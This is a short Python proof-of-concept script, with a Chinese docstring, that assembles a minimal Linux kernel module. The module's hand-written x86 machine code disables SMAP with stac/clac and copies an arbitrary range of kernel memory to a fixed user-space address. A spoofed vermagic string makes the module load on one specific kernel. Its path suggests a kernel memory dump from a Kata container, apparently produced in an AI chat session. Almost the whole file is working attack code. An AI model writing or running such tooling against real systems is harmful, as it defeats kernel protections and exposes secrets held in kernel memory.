#!/usr/bin/env python3
"""生成"把内核内存 src/len 拷到用户态固定地址 dst"的最小 .ko（stac/clac 处理 SMAP）"""
import struct, sys
sys.path.insert(0, "/home/user/Doubao/chats/38460098737462530/kata-kernel-dump/poc")
from mkko2 import build  # 复用 ELF 组装

def copy_code(src, dst, ln):
    c  = b"\x48\xbe" + struct.pack("<Q", src)   # mov rsi, src
    c += b"\x48\xbf" + struct.pack("<Q", dst)   # mov rdi, dst
    c += b"\x48\xb9" + struct.pack("<Q", ln)    # mov rcx, len
    c += b"\x0f\x01\xcb"                        # stac
    c += b"\xf3\xa4"                            # rep movsb
    c += b"\x0f\x01\xca"                        # clac
    c += b"\x31\xc0\xc3"                        # xor eax,eax; ret
    return c

if __name__ == "__main__":
    src = int(sys.argv[1], 16)
    ln  = int(sys.argv[2], 0)
    dst = int(sys.argv[3], 16) if len(sys.argv) > 3 else 0x30000000
    out = sys.argv[4] if len(sys.argv) > 4 else "/tmp/d.ko"
    build(src, b"", out, "6.6.95.bck.4-rc6-amd64 SMP mod_unload modversions ",
          name=("dmod%05d" % (__import__("os").getpid() % 100000)).encode(), code=copy_code(src, dst, ln))
    print("dst=%#x len=%d" % (dst, ln))
